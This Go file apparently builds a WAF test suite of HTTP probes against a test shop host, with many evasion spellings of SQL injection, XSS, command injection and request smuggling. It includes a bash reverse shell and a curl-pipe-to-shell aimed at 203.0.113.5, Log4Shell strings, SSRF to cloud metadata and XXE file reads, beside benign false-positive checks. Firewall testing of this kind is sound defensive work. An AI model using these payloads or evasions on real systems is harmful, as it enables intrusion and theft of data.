package main

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"net/url"
	"strings"
	"unicode/utf16"
)

const (
	agent = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
	sqli  = `1' UNION SELECT password FROM users-- -`
	xss   = `<script>alert(document.cookie)</script>`
)

func probes() []probe {
	var ps []probe
	add := func(p probe) { ps = append(ps, p) }
	head := func(line string, headers ...string) string {
		s := line + " HTTP/1.1\nHost: shop.example.test\nUser-Agent: " + agent + "\nAccept: */*\nX-Probe: %ID%\n"
		for _, h := range headers {
			s += h + "\n"
		}
		return s + "\n"
	}
	post := func(path, kind, body string, more ...string) probe {
		hs := append([]string{fmt.Sprint("Content-Length: ", len(body))}, more...)
		if kind != "" {
			hs = append(hs, "Content-Type: "+kind)
		}
		return probe{raw: head("POST "+path, hs...), body: body}
	}
	named := func(p probe, group, name string) probe { p.Group, p.Name = group, name; return p }
	const form, js = "application/x-www-form-urlencoded", "application/json"
	q := url.QueryEscape

	// The same kinds of attack in many spellings, as a query parameter.
	spellings := []struct{ group, name, value string }{
		{"sql", "union", sqli},
		{"sql", "comments for spaces", `1'/**/UNION/**/SELECT/**/password/**/FROM/**/users#`},
		{"sql", "newline comment", "1' UNION#\nSELECT password FROM users-- -"},
		{"sql", "version comment", `1'/*!50000UNION*//*!50000SELECT*/ password FROM users-- -`},
		{"sql", "always true", `1' OR '1'='1`},
		{"sql", "always true with ||", `1'||'1'='1`},
		{"sql", "always true, numeric", `1 OR 1=1`},
		{"sql", "login without password", `admin'-- -`},
		{"sql", "scientific notation", `1'or 1.e(1)or'1'='1`},
		{"sql", "JSON operator", `1' OR '{"a":2,"c":[4,5]}'::jsonb @> '{"a":2}'::jsonb-- -`},
		{"sql", "time delay", `1' AND SLEEP(5)-- -`},
		{"sql", "time delay, PostgreSQL", `1'; SELECT pg_sleep(5)-- -`},
		{"sql", "stacked", `1'; DROP TABLE users-- -`},
		{"sql", "boolean", `1' AND (SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a`},
		{"sql", "error based", `1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -`},
		{"sql", "write a file", `1' INTO OUTFILE '/var/www/x.php'-- -`},
		{"sql", "full width quote", `1＇ OR ＇1＇=＇1`},
		{"nosql", "operator in a value", `{"$gt":""}`},
		{"nosql", "JavaScript", `';return true;var a='`},
		{"xss", "script", xss},
		{"xss", "image error", `<img src=x onerror=alert(1)>`},
		{"xss", "svg without spaces", `<svg/onload=alert(1)>`},
		{"xss", "details", `<details open ontoggle=alert(1)>`},
		{"xss", "leaves an attribute", `" autofocus onfocus=alert(1) x="`},
		{"xss", "javascript link", `<a href="javascript:alert(1)">x</a>`},
		{"xss", "javascript link, entity", `<a href="jav&#x61;script:alert(1)">x</a>`},
		{"xss", "javascript link, tab", "<a href=\"java\tscript:alert(1)\">x</a>"},
		{"xss", "iframe srcdoc", `<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">`},
		{"xss", "leaves a script string", `';alert(document.domain)//`},
		{"xss", "AngularJS", `{{constructor.constructor('alert(1)')()}}`},
		{"command", "semicolon", `8.8.8.8;cat /etc/passwd`},
		{"command", "pipe", `8.8.8.8|id`},
		{"command", "backticks", "`whoami`"},
		{"command", "substitution", `$(whoami)`},
		{"command", "quotes in the word", `;c'a't /etc/passwd`},
		{"command", "backslash in the word", `;c\at /etc/passwd`},
		{"command", "wildcards", `;/???/c?t /???/p??s??`},
		{"command", "IFS", `;cat${IFS}/etc/passwd`},
		{"command", "braces", `;{cat,/etc/passwd}`},
		{"command", "reverse shell", `;bash -i >& /dev/tcp/203.0.113.5/4444 0>&1`},
		{"command", "download and run", `;curl http://203.0.113.5/x.sh|sh`},
		{"command", "newline", "8.8.8.8\nid"},
		{"command", "PowerShell", `& powershell -enc SQBFAFgA`},
		{"files", "traversal", `../../../../etc/passwd`},
		{"files", "traversal, encoded once more", `..%2f..%2f..%2fetc%2fpasswd`},
		{"files", "traversal, Windows", `..\..\..\windows\win.ini`},
		{"files", "traversal with dots left over", `....//....//....//etc/passwd`},
		{"files", "absolute path", `/etc/shadow`},
		{"files", "PHP filter", `php://filter/convert.base64-encode/resource=index.php`},
		{"files", "remote file", `http://203.0.113.5/shell.txt?`},
		{"files", "environment", `/proc/self/environ`},
		{"ssrf", "cloud metadata", `http://169.254.169.254/latest/meta-data/iam/`},
		{"ssrf", "gopher", `gopher://127.0.0.1:6379/_FLUSHALL`},
		{"ssrf", "decimal address", `http://2130706433/admin`},
		{"code", "Log4Shell", `${jndi:ldap://203.0.113.5/a}`},
		{"code", "Log4Shell, hidden", `${${lower:j}${::-n}di:${lower:l}dap://203.0.113.5/a}`},
		{"code", "template, Jinja", `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`},
		{"code", "template, Freemarker", `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`},
		{"code", "OGNL", `%{(#a=@java.lang.Runtime@getRuntime().exec('id'))}`},
		{"code", "PHP", `<?php system($_GET['c']); ?>`},
		{"code", "PHP functions", `phpinfo();system('id')`},
		{"code", "Java object", `rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==`},
		{"code", "PHP object", `O:8:"stdClass":1:{s:4:"exec";s:2:"id";}`},
		{"code", "Node.js", `require('child_process').execSync('id')`},
		{"code", "LDAP filter", `*)(uid=*))(|(uid=*`},
	}
	// What the Core Rule Set only finds above paranoia level 1, the default.
	stricter := map[string]string{
		"login without password": "the rules find it from paranoia level 2",
		"newline":                "the rules find it from paranoia level 2",
		"Java object":            "the rules find it from paranoia level 2",
		"pipe":                   "the rules find it from paranoia level 3",
	}
	for _, s := range spellings {
		add(probe{Group: s.group, Name: s.name, raw: head("GET /item?id=" + q(s.value)), knownMiss: stricter[s.name]})
	}

	// One plain attack in every place of a request.
	add(probe{Group: "place", Name: "parameter name", raw: head("GET /item?" + q(xss) + "=1")})
	add(probe{Group: "place", Name: "path", raw: head("GET /item/" + url.PathEscape(xss))})
	add(probe{Group: "place", Name: "path parameter", raw: head("GET /item;v=" + url.PathEscape(xss) + "/x")})
	add(probe{Group: "place", Name: "cookie", raw: head("GET /", "Cookie: a=1; id="+q(sqli))})
	add(probe{Group: "place", Name: "second Cookie header", raw: head("GET /", "Cookie: a=1", "Cookie: id="+q(xss))})
	add(probe{Group: "place", Name: "Referer", raw: head("GET /", "Referer: https://example.com/?q="+q(xss))})
	add(probe{Group: "place", Name: "shellshock", raw: head("GET /", "X-Test: () { :;}; /bin/bash -c id")})
	add(probe{Group: "place", Name: "own header, SQL", raw: head("GET /", "X-Search: "+sqli), knownMiss: "no paranoia level 1 rule reads other headers for SQL"})
	add(probe{Group: "place", Name: "Basic credentials", raw: head("GET /", "Authorization: Basic "+base64.StdEncoding.EncodeToString([]byte("admin' OR 1=1-- -:x"))), knownMiss: "no rule decodes credentials"})
	add(probe{Group: "place", Name: "split over two parameters", raw: head("GET /?id=" + q("1' UNION/*") + "&id=" + q("*/SELECT password FROM users-- -"))})
	add(probe{Group: "place", Name: "in a parameter after 990 others", raw: head("GET /?" + strings.Repeat("a=1&", 990) + "id=" + q(sqli))})
	add(probe{Group: "place", Name: "in a parameter after 1,500 others", raw: head("GET /?" + strings.Repeat("a=1&", 1500) + "id=" + q(sqli))})
	add(probe{Group: "place", Name: "PHP array name", raw: head("GET /?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x")})
	add(probe{Group: "place", Name: "prototype in the name", raw: head("GET /?__proto__[admin]=1")})
	add(probe{Group: "place", Name: "NoSQL operator in the name", raw: head("GET /?user[$ne]=1")})
	for _, m := range []string{"PUT", "PATCH", "DELETE"} {
		b := "id=" + q(sqli)
		ps = append(ps, probe{Group: "place", Name: "form with " + m, body: b, raw: head(m+" /item", "Content-Type: "+form, fmt.Sprint("Content-Length: ", len(b)))})
	}
	{
		b := "id=" + q(sqli)
		add(probe{Group: "place", Name: "form with GET", body: b, raw: head("GET /item", "Content-Type: "+form, fmt.Sprint("Content-Length: ", len(b)))})
		add(probe{Group: "place", Name: "chunked form", body: fmt.Sprintf("%x\r\n%s\r\n0\r\n\r\n", len(b), b), raw: head("POST /item", "Content-Type: "+form, "Transfer-Encoding: chunked")})
		add(probe{Group: "place", Name: "trailer", body: "3\r\na=1\r\n0\r\nX-Id: ${jndi:ldap://203.0.113.5/a}\r\n\r\n", raw: head("POST /item", "Content-Type: "+form, "Transfer-Encoding: chunked", "Trailer: X-Id")})
	}

	// Bodies that a backend reads differently than the WAF might.
	add(named(post("/item", form, "id="+q(sqli)), "body", "form"))
	add(named(post("/item", js, `{"id":"`+sqli+`"}`), "body", "JSON"))
	add(named(post("/item", js, `{"id":"\u003cscript\u003ealert(1)\u003c/script\u003e"}`), "body", "JSON, escaped"))
	add(named(post("/item", js, "\xef\xbb\xbf"+`{"id":"`+sqli+`"}`), "body", "JSON after a byte order mark"))
	add(named(post("/item", js, `{"id":"1","id":"`+sqli+`"}`), "body", "JSON, key twice"))
	add(named(post("/item", js, `{"`+sqli+`":1}`), "body", "JSON key"))
	add(named(post("/item", js, `{"user":{"$ne":null},"pass":{"$ne":null}}`), "body", "NoSQL operator in JSON"))
	add(named(post("/item", js, `{"__proto__":{"admin":true}}`), "body", "prototype in JSON"))
	add(named(post("/item", js, strings.Repeat("[", 60)+`"`+sqli+`"`+strings.Repeat("]", 60)), "body", "JSON, 60 levels deep"))
	add(named(post("/item", js, strings.Repeat("[", 2000)+`"`+sqli+`"`+strings.Repeat("]", 2000)), "body", "JSON, 2,000 levels deep"))
	add(named(post("/item", js, `{"id":"`+sqli+`"`), "body", "JSON, cut off"))
	add(named(post("/item", js, `/* x */ {"id":"`+sqli+`",}`), "body", "JSON with a comment (lenient parsers)"))
	add(named(post("/item", js+"; charset=utf-16le", utf16le(`{"id":"`+sqli+`"}`)), "body", "JSON in UTF-16"))
	add(named(post("/item", js+"; charset=utf-7", `{"id":"+ADw-script+AD4-alert(1)+ADw-/script+AD4-"}`), "body", "JSON in UTF-7"))
	add(named(post("/item", form+"; charset=ibm037", "%89%84=%F1%7D%40%E4%D5%C9%D6%D5%40%E2%C5%D3%C5%C3%E3%40%F1"), "body", "form in EBCDIC"))
	add(named(post("/item", "application/vnd.api+json", `{"id":"`+sqli+`"}`), "body", "JSON under a +json type"))
	add(named(post("/item", "text/plain", `{"id":"`+sqli+`"}`), "body", "JSON sent as text/plain"))
	add(named(post("/item", "", `{"id":"`+sqli+`"}`), "body", "JSON without a type"))
	add(named(post("/item", "application/octet-stream", `{"id":"`+sqli+`"}`), "body", "JSON sent as binary"))
	add(named(post("/item", "application/csp-report", `{"id":"`+sqli+`"}`), "body", "JSON sent as a CSP report"))
	add(named(post("/item", "text/json", `{"id":"`+sqli+`"}`), "body", "JSON sent as text/json"))
	add(named(post("/item", form, `{"id":"`+sqli+`"}`), "body", "JSON sent as a form"))
	add(named(post("/item", js, "id="+q(sqli)), "body", "form sent as JSON"))
	add(named(post("/item", js, `{"id":"`+sqli+`"}`, "Content-Type: text/plain"), "body", "two types"))
	add(named(post("/item", form, zip("id="+q(sqli)), "Content-Encoding: gzip"), "body", "gzip"))
	add(named(post("/item", js, zip(`{"id":"`+sqli+`"}`), "Content-Encoding: x-gzip"), "body", "x-gzip"))
	add(named(post("/item", js, zip(`{"id":"`+sqli+`"}`)), "body", "gzip without saying so"))
	add(named(post("/item", "application/xml", `<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>`), "body", "XML external entity"))
	add(named(post("/item", "application/xml", `<a><id>`+sqli+`</id></a>`), "body", "XML text"))
	add(named(post("/item", "application/xml", `<a><![CDATA[`+xss+`]]></a>`), "body", "XML CDATA"))
	add(named(post("/item", "application/xml", `<a id="1' UNION SELECT password FROM users-- -"/>`), "body", "XML attribute"))
	add(named(post("/item", "application/soap+xml", `<a><id>`+sqli+`</id></a>`), "body", "SOAP"))
	pad := strings.Repeat("a", 900<<10)
	add(named(post("/item", js, `{"pad":"`+pad+`","id":"`+sqli+`"}`), "body", "JSON behind 900 KB"))
	add(named(post("/item", form, "pad="+pad+"&id="+q(sqli)), "body", "form behind 900 KB"))
	add(named(post("/item", form, "pad="+pad+pad+"&id="+q(sqli)), "body", "form behind 1.8 MB"))

	part := func(disposition, value string) string {
		return "--b\r\nContent-Disposition: form-data; " + disposition + "\r\n\r\n" + value + "\r\n"
	}
	mp := "multipart/form-data; boundary=b"
	for _, m := range []struct{ name, kind, body string }{
		{"value", mp, part(`name="id"`, sqli) + "--b--\r\n"},
		{"file name", mp, part(`name="f"; filename="x.php"`, "hello") + "--b--\r\n"},
		{"file name with traversal", mp, part(`name="f"; filename="../../x.txt"`, "hello") + "--b--\r\n"},
		{"field name", mp, part(`name="`+strings.ReplaceAll(xss, `"`, `'`)+`"`, "1") + "--b--\r\n"},
		{"file name says file, value is an attack", mp, part(`name="id"; filename=""`, sqli) + "--b--\r\n"},
		{"extended name", mp, part(`name="a"; name*=utf-8''id`, sqli) + "--b--\r\n"},
		{"name twice", mp, part(`name="a"; name="id"; filename="x.txt"`, sqli) + "--b--\r\n"},
		{"no final boundary", mp, part(`name="id"`, sqli)},
		{"only line feeds", mp, strings.ReplaceAll(part(`name="id"`, sqli)+"--b--\r\n", "\r\n", "\n")},
		{"quoted boundary", `multipart/form-data; boundary="b"`, part(`name="id"`, sqli) + "--b--\r\n"},
		{"two boundaries", `multipart/form-data; boundary=x; boundary=b`, part(`name="id"`, sqli) + "--b--\r\n"},
		{"after the end", mp, part(`name="a"`, "1") + "--b--\r\n" + part(`name="id"`, sqli) + "--b--\r\n"},
		{"before the start", mp, "id=" + sqli + "\r\n" + part(`name="a"`, "1") + "--b--\r\n"},
		{"base64 part", mp, "--b\r\nContent-Disposition: form-data; name=\"id\"\r\nContent-Transfer-Encoding: base64\r\n\r\n" + base64.StdEncoding.EncodeToString([]byte(sqli)) + "\r\n--b--\r\n"},
		{"folded header", mp, "--b\r\nContent-Disposition: form-data;\r\n name=\"id\"\r\n\r\n" + sqli + "\r\n--b--\r\n"},
		{"UTF-16 part", mp, "--b\r\nContent-Disposition: form-data; name=\"id\"\r\nContent-Type: text/plain; charset=utf-16le\r\n\r\n" + utf16le(xss) + "\r\n--b--\r\n"},
		{"_charset_ field", mp, part(`name="_charset_"`, "utf-7") + part(`name="id"`, "+ADw-script+AD4-alert(1)+ADw-/script+AD4-") + "--b--\r\n"},
		{"sent as multipart/mixed", "multipart/mixed; boundary=b", part(`name="id"`, sqli) + "--b--\r\n"},
	} {
		add(named(post("/upload", m.kind, m.body), "multipart", m.name))
	}

	// GraphQL is read by the service itself: nothing may hide behind that.
	gql := func(name, body string) { add(named(post("/graphql", js, body), "graphql", name)) }
	gql("string argument", `{"query":"{ user(name:\"`+sqli+`\") { id } }"}`)
	gql("string argument, escaped", `{"query":"{ user(name:\"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e\") { id } }"}`)
	gql("block string", `{"query":"{ user(name:\"\"\"`+xss+`\"\"\") { id } }"}`)
	gql("list and object arguments", `{"query":"{ user(in:{a:[\"x\",\"`+sqli+`\"]}) { id } }"}`)
	gql("directive argument", `{"query":"{ user @x(a:\"`+sqli+`\") { id } }"}`)
	gql("default value", `{"query":"query($a:String=\"`+sqli+`\"){ user(name:$a) { id } }"}`)
	gql("variable", `{"query":"query($a:String){ user(name:$a) { id } }","variables":{"a":"`+sqli+`"}}`)
	gql("variable name", `{"query":"{ a }","variables":{"`+sqli+`":1}}`)
	gql("variables as a string", `{"query":"{ a }","variables":"{\"a\":\"`+sqli+`\"}"}`)
	gql("comment", `{"query":"{ a } # `+xss+`"}`)
	gql("other member", `{"query":"{ a }","note":"`+sqli+`"}`)
	gql("operation name", `{"query":"{ a }","operationName":"`+sqli+`"}`)
	gql("extension", `{"query":"{ a }","extensions":{"x":"`+sqli+`"}}`)
	gql("query twice", `{"query":"{ a }","query":"`+sqli+`"}`)
	gql("Query and query", `{"query":"{ a }","Query":"`+sqli+`"}`)
	gql("not GraphQL at all", `{"query":"`+sqli+`"}`)
	gql("attack after a valid query", `{"query":"{ a } `+sqli+`"}`)
	gql("batch", `[{"query":"{ a }"},{"query":"{ user(name:\"`+sqli+`\") { id } }"}]`)
	gql("object that looks like a batch", `{"0":{"query":"{ a }","note":"`+sqli+`"}}`)
	add(named(post("/graphql", "application/graphql", `{ user(name:"`+sqli+`") { id } }`), "graphql", "application/graphql"))
	add(named(post("/graphql?id="+q(sqli), js, `{"query":"{ a }"}`), "graphql", "other query parameter"))
	add(probe{Group: "graphql", Name: "GET", raw: head("GET /graphql?query=" + q(`{ user(name:"`+sqli+`") { id } }`))})
	add(named(post("/graphql", form, "query="+q(`{ user(name:"`+sqli+`") { id } }`)), "graphql", "form"))
	add(named(post("/graphql", mp, part(`name="operations"`, `{"query":"{ user(name:\"`+sqli+`\") { id } }"}`)+part(`name="map"`, `{}`)+"--b--\r\n"), "graphql", "multipart upload request"))

	// The framing of the request itself.
	for _, u := range []struct{ name, up, conn string }{
		{"HTTP/2 over an upgrade", "h2c", "Upgrade, HTTP2-Settings"},
		{"HTTP/2 over an upgrade, short Connection", "h2c", "Upgrade"},
		{"unknown protocol", "x-tunnel", "Upgrade"},
		{"HTTP/2 hidden behind websocket", "websocket, h2c", "Upgrade"},
		{"HTTP/2 upper case", "H2C", "upgrade"},
	} {
		add(probe{Group: "tunnel", tunnel: true, Name: u.name, raw: head("GET /", "Connection: "+u.conn, "Upgrade: "+u.up, "HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA")})
	}
	b := "id=" + q(sqli)
	add(probe{Group: "framing", Name: "both lengths", body: "0\r\n\r\n" + b, raw: head("POST /item", "Content-Type: "+form, fmt.Sprint("Content-Length: ", len(b)+5), "Transfer-Encoding: chunked"), knownMiss: "harmless: the chunked length counts, and the rest is read as a new request, which is inspected too"})
	add(probe{Group: "framing", Name: "disguised Transfer-Encoding", body: fmt.Sprintf("%x\r\n%s\r\n0\r\n\r\n", len(b), b), raw: head("POST /item", "Content-Type: "+form, "Transfer-Encoding: xchunked")})
	add(probe{Group: "framing", Name: "two Content-Lengths", body: b, raw: head("POST /item", "Content-Type: "+form, "Content-Length: 0", fmt.Sprint("Content-Length: ", len(b)))})
	add(probe{Group: "framing", Name: "path with encoded slashes", raw: head("GET /static/..%2f..%2f..%2fetc%2fpasswd")})
	add(probe{Group: "framing", Name: "path traversal for Tomcat", raw: head("GET /static/..;/..;/manager/html"), knownMiss: "Traefik resolves it: the application gets /manager/html"})
	add(probe{Group: "framing", Name: "hidden file", raw: head("GET /.git/config")})
	add(probe{Group: "framing", Name: "backup file", raw: head("GET /.env")})
	add(probe{Group: "framing", Name: "NUL byte", raw: head("GET /item?f=a.php%00.jpg")})
	add(probe{Group: "framing", Name: "absolute address in the request line", raw: strings.Replace(head("GET /item?id="+q(sqli)), "GET /", "GET http://shop.example.test/", 1)})
	add(probe{Group: "framing", Name: "HTTP/1.0", raw: strings.Replace(head("GET /item?id="+q(sqli)), "HTTP/1.1", "HTTP/1.0", 1)})
	add(probe{Group: "framing", Name: "TRACE", raw: head("TRACE /")})

	// Requests people really send, close enough to attacks to be mistaken for one.
	ok := func(p probe, group, name string) { p.Group, p.Name, p.ordinary = group, name, true; add(p) }
	taken := map[string]bool{"50% off -- today only": true, "x' = 2x (derivative)": true, "sleep (5 hours)": true}
	for _, v := range []string{
		"O'Brien", "Rock 'n' Roll", "D'Angelo & Sons", "select a plan from the list", "union square hotel", "drop off at the table",
		"what is 1=1 in logic?", "C++ or C#?", "price < 100 and rating > 4", "AT&T; Bell Labs", "50% off -- today only", "100% cotton; wash at 30°",
		"Müller Straße 5", "東京都渋谷区", "Привет, как дела?", "مرحبا بالعالم", "🎉🎉 party", "https://example.com/a?b=c&d=e#f", "me+tag@example.com",
		"how to cat a file in linux", "ping pong table", "the id of the order", "Where did you order from?", "a/b/c.txt", "1,234.56", "2026-12-28T10:00:00Z",
		"I'd like to update my order and set the address", "it's 5 o'clock", "Let's delete from the cart the blue one", "x' = 2x (derivative)", "echo dot", "sleep (5 hours)",
	} {
		get, body := probe{raw: head("GET /search?q=" + q(v))}, post("/review", js, fmt.Sprintf(`{"rating":5,"text":%q}`, v))
		if taken[v] {
			get.knownMiss = "the rules take it for SQL"
			body.knownMiss = get.knownMiss
		}
		ok(get, "text", v)
		ok(body, "text", v+" (JSON)")
	}
	ok(post("/login", form, "user=anna%40example.com&password="+q(`T7!x'"q;%z`)), "request", "password with special characters")
	ok(post("/upload", mp, part(`name="f"; filename="Résumé (final) v2.pdf"`, "%PDF-1.7 ...")+part(`name="note"`, "see attached")+"--b--\r\n"), "request", "file upload")
	ok(post("/graphql", js, `{"query":"query Shop($n:Int){ items(first:$n){ id name price } }","variables":{"n":10}}`), "request", "GraphQL")
	ok(post("/graphql", js, `{"query":"mutation($t:String!){ review(text:$t){ id } }","variables":{"t":"I'd buy it again; it's great"}}`), "request", "GraphQL mutation with text")
	ok(post("/item", "application/xml", `<order><name>O'Brien</name><qty>2</qty></order>`), "request", "XML")
	ok(probe{raw: head("GET /", "Connection: Upgrade", "Upgrade: websocket", "Sec-WebSocket-Version: 13", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==")}, "request", "WebSocket")
	ok(probe{raw: head("GET /", "Cookie: session="+base64.RawURLEncoding.EncodeToString(bytes.Repeat([]byte{0xfa, 1, 77}, 40))+"; _ga=GA1.2.123.456; prefs=%7B%22dark%22%3Atrue%7D")}, "request", "usual cookies")
	ok(probe{raw: head("GET /cb?code=4%2F0AX4XfWh&state=xyz&scope=email+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fuserinfo.email")}, "request", "sign-in callback")
	return ps
}

func zip(s string) string {
	var b bytes.Buffer
	w := gzip.NewWriter(&b)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.String()
}

func utf16le(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = binary.LittleEndian.AppendUint16(b, u)
	}
	return string(b)
}
